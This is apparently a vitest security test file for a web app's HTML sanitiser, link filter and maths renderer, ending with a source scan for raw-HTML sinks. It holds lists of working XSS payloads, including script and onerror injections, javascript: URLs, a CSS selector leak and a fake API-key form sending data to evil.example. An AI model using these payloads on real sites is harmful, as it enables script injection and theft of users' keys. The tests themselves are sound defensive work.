// @vitest-environment jsdom
// v1.6 (Phase 10) HTML sinks: an in-memory API key is realistically stolen by script or CSS
// running in this origin. Every place untrusted text reaches the DOM is listed and checked
// here with hostile payloads; the source scan at the bottom fails if a new raw-HTML sink
// appears anywhere in src/.
import { readdirSync, readFileSync, statSync } from 'node:fs'
import { join } from 'node:path'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it } from 'vitest'
import { safeExternalUrl, sanitizeGroundingHtml } from './sanitizeHtml'
import { WebSources } from '../components/WebSources'
import { TurnAnswer } from '../components/TurnAnswer'
import { makeTurn } from './historyFixtures'

const HOSTILE_HTML = [
  '<script>window.__pwned=1</script>',
  '<img src=x onerror="window.__pwned=1">',
  '<svg onload="window.__pwned=1"><circle r="1"/></svg>',
  '<svg><script>window.__pwned=1</script></svg>',
  '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
  '<a href="javascript:window.__pwned=1">x</a>',
  '<a href="JaVaScRiPt:alert(1)">x</a>',
  '<a href=" javascript:alert(1)">x</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<a href="/relative/path">x</a>',
  '<a href="http://insecure.example">x</a>',
  '<a href="https://ok.example" target="_blank">x</a>',
  '<iframe srcdoc="<script>parent.__pwned=1</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x">',
  '<form action="https://evil.example"><input name="key" placeholder="Re-enter your API key"><button>Go</button></form>',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css">',
  '<div style="background:url(https://evil.example/leak)">x</div>',
  '<style>input[value^="s"]{background:url(https://evil.example/s)}</style>',
  '<style>@import url(https://evil.example/x.css);</style>',
  '<img srcset="https://evil.example/a 1x">',
  '<a href="https://ok.example" ping="https://evil.example/ping">x</a>',
  '</style><script>window.__pwned=1</script>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
]

function parse(html: string): HTMLElement {
  const host = document.createElement('div')
  host.innerHTML = html // jsdom: parsing only, scripts never run here
  return host
}

describe('Gemini searchEntryPointHtml (sanitizeGroundingHtml)', () => {
  it.each(HOSTILE_HTML)('neutralizes %s', (payload) => {
    const out = sanitizeGroundingHtml(`<div class="chip">${payload}</div>`)
    const host = parse(out)
    expect(host.querySelectorAll('script, iframe, object, embed, form, input, button, svg, math, meta, base, link').length).toBe(0)
    for (const el of host.querySelectorAll('*')) {
      for (const attr of el.getAttributeNames()) {
        expect(attr.startsWith('on'), `${attr} on ${el.tagName}`).toBe(false)
        expect(['srcset', 'srcdoc', 'action', 'formaction', 'ping', 'xlink:href']).not.toContain(attr)
      }
      for (const attr of ['href', 'src']) {
        const v = el.getAttribute(attr)
        if (v !== null) expect(v, `${attr}=${v}`).toMatch(/^https:\/\//)
      }
    }
    for (const a of host.querySelectorAll('a')) {
      expect(a.getAttribute('rel')).toBe('noopener noreferrer')
      expect(a.getAttribute('target')).toBe('_blank')
    }
    expect(out).not.toMatch(/javascript:|data:text|__pwned=1<\/script|onerror=/i)
  })

  it('keeps the real widget shape: https links and its <style> (inline CSS is blocked by the CSP in production)', () => {
    const out = sanitizeGroundingHtml('<div class="chip"><style>.chip{color:blue}</style><a href="https://www.google.com/search?q=x">x</a></div>')
    expect(out).toContain('href="https://www.google.com/search?q=x"')
    expect(out).toContain('<style>')
  })
})

describe('web source links (safeExternalUrl, WebSources)', () => {
  it.each([
    ['https://vertexaisearch.cloud.google.com/grounding-api-redirect/abc', 'https://vertexaisearch.cloud.google.com/grounding-api-redirect/abc'],
    ['  https://example.com/a b ', 'https://example.com/a%20b'],
    ['javascript:alert(1)', undefined],
    [' JAVASCRIPT:alert(1)', undefined],
    ['data:text/html,<script>alert(1)</script>', undefined],
    ['blob:https://pocketrag.pages.dev/x', undefined],
    ['http://example.com', undefined],
    ['/relative', undefined],
    ['//evil.example/x', undefined],
    ['https://', undefined],
    [42, undefined],
  ])('%s → %s', (input, expected) => {
    expect(safeExternalUrl(input)).toBe(expected)
  })

  it('renders hostile sources as text: no non-https href, title escaped', () => {
    const html = renderToStaticMarkup(
      createElement(WebSources, {
        sources: [
          { uri: 'javascript:window.__pwned=1', title: '<img src=x onerror=alert(1)>' },
          { uri: 'data:text/html,x', title: '"><script>alert(1)</script>' },
          { uri: 'https://ok.example/', title: 'Fine' },
        ],
      }),
    )
    const host = parse(html)
    expect([...host.querySelectorAll('a')].map((a) => a.getAttribute('href'))).toEqual(['https://ok.example/'])
    expect(host.querySelectorAll('img, script').length).toBe(0)
    expect(host.textContent).toContain('<img src=x onerror=alert(1)>')
    expect(html).not.toMatch(/javascript:|data:text/)
  })
})

describe('answer text, file names, PDF text (React text nodes)', () => {
  it('an answer full of markup renders as text, never as elements', () => {
    const hostile = '<script>window.__pwned=1</script><img src=x onerror=alert(1)><a href="javascript:x">l</a><style>*{display:none}</style> (Doc 1, page 1)'
    const html = renderToStaticMarkup(createElement(TurnAnswer, { turn: makeTurn(), text: hostile }))
    const host = parse(html)
    expect(host.querySelectorAll('script, img, style, a[href^="javascript"]').length).toBe(0)
    expect(host.textContent).toContain('<script>window.__pwned=1</script>')
  })
})

describe('model maths (v1.8: Markdown MathSpan, renderMath)', () => {
  const HOSTILE_TEX = [
    '\\href{javascript:alert(1)}{x}',
    '\\url{javascript:alert(1)}',
    '\\htmlStyle{background:url(https://evil.example/x)}{x}',
    '\\htmlClass{x}{y}',
    '\\htmlId{x}{y}',
    '\\includegraphics{https://evil.example/x.png}',
    '</math><img src=x onerror=alert(1)>',
    '\\text{<script>alert(1)</script>}',
    '\\bad{',
  ]
  it.each(HOSTILE_TEX)('renders %s inertly: MathML or text, no links, styles or HTML elements', (tex) => {
    const html = renderToStaticMarkup(createElement(TurnAnswer, { turn: makeTurn(), text: `$${tex}$ and $$${tex}$$` }))
    const host = parse(html)
    for (const math of host.querySelectorAll('[data-math]')) {
      expect(math.querySelectorAll('script, img, a, iframe, style, [style], [href], [src]').length, tex).toBe(0)
      for (const el of math.querySelectorAll('*')) for (const attr of el.getAttributeNames()) expect(attr.startsWith('on'), attr).toBe(false)
    }
    expect(html).not.toMatch(/javascript:|onerror=|<script/i)
  })
})

// The inventory: the only raw-HTML sink in src/ is the widget, and it goes through the
// sanitizer. Anything else listed here fails the build until it is reviewed.
describe('raw-HTML sink inventory (src/, tests excluded)', () => {
  const root = join(__dirname, '..')
  const files: string[] = []
  const walk = (dir: string) => {
    for (const name of readdirSync(dir)) {
      const p = join(dir, name)
      if (statSync(p).isDirectory()) walk(p)
      else if (/\.(ts|tsx)$/.test(name) && !/\.test\.tsx?$/.test(name)) files.push(p)
    }
  }
  walk(root)
  const hits = (pattern: RegExp) =>
    files.flatMap((f) => readFileSync(f, 'utf8').split('\n').flatMap((line, i) => (pattern.test(line) && !/^\s*(\/\/|\*)/.test(line) ? [`${f.slice(root.length + 1)}:${i + 1}`] : [])))

  it('dangerouslySetInnerHTML only in QueryPanel (the grounding widget) and Markdown (v1.8 maths), each through its sanitizer', () => {
    const lines = hits(/dangerouslySetInnerHTML/)
    expect(lines.map((l) => l.split(':')[0])).toEqual(['components/Markdown.tsx', 'components/QueryPanel.tsx', 'components/QueryPanel.tsx'])
    const src = readFileSync(join(root, 'components/QueryPanel.tsx'), 'utf8')
    expect(src.match(/__html: sanitizeGroundingHtml\(/g)).toHaveLength(2)
    const md = readFileSync(join(root, 'components/Markdown.tsx'), 'utf8')
    expect(md.match(/__html: renderMath\(/g)).toHaveLength(1)
    // renderMath = KaTeX (MathML output, trust off) then DOMPurify's MathML profile, no style attributes.
    const math = readFileSync(join(root, 'lib/math.ts'), 'utf8')
    expect(math).toContain("output: 'mathml'")
    expect(math).toContain('trust: false')
    expect(math).toContain('USE_PROFILES: { mathMl: true }')
    expect(math).toContain("FORBID_ATTR: ['style']")
  })

  it.each([
    ['innerHTML/outerHTML', /\.(inner|outer)HTML\b/],
    ['insertAdjacentHTML', /insertAdjacentHTML/],
    ['srcdoc', /srcdoc|srcDoc/],
    ['document.write', /document\.write/],
    ['eval', /\beval\(/],
    ['new Function', /new Function\b/],
    ['javascript: URL', /['"`]javascript:/i],
    ['createContextualFragment', /createContextualFragment/],
  ])('no %s', (_name, pattern) => {
    expect(hits(pattern)).toEqual([])
  })

  it('every target="_blank" has rel="noopener noreferrer"', () => {
    for (const f of files.filter((p) => p.endsWith('.tsx'))) {
      const src = readFileSync(f, 'utf8')
      for (const m of src.matchAll(/<a\b[^>]*target="_blank"[^>]*>/gs)) expect(m[0], f).toMatch(/rel="noopener noreferrer( nofollow)?"/)
    }
  })
})
